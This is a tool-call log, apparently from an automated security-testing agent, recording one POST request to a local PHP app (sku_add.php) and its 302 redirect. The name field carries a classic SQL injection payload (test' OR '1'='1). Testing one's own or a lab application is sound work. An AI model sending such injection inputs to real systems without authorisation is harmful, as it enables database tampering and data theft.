# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5-1
- **Identifier**: sku_add_sqli_test
- **Call ID**: 3EP9ajUq6QLXQecFvnosmxafEhO

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: sku=sqli_test&name=test' OR '1'='1&description=xss_test
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_add.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_add.php)
[info] request packet (315 bytes):
POST /sku_add.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 65

sku=sqli_test&name=test%27+OR+%271%27%3D%271&description=xss_test
[info] remote 127.0.0.1:8081 is open
[info] dns: 172ns, connect: 157.005µs, server: 5.923313ms, total: 6.362848ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] request packet [size:315] saved to /home/djx/yakit-projects/temp/http-request-69516306.txt
[info] response packet [size:202] saved to /home/djx/yakit-projects/temp/http-response-2245575249.txt
[info] response packet (202 bytes):
HTTP/1.1 302 Found
Date: Fri, 29 May 2026 15:43:23 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Location: sku_system.php
Content-Type: text/html; charset=UTF-8
Content-Length: 0


``````````

## STDERR

(empty)
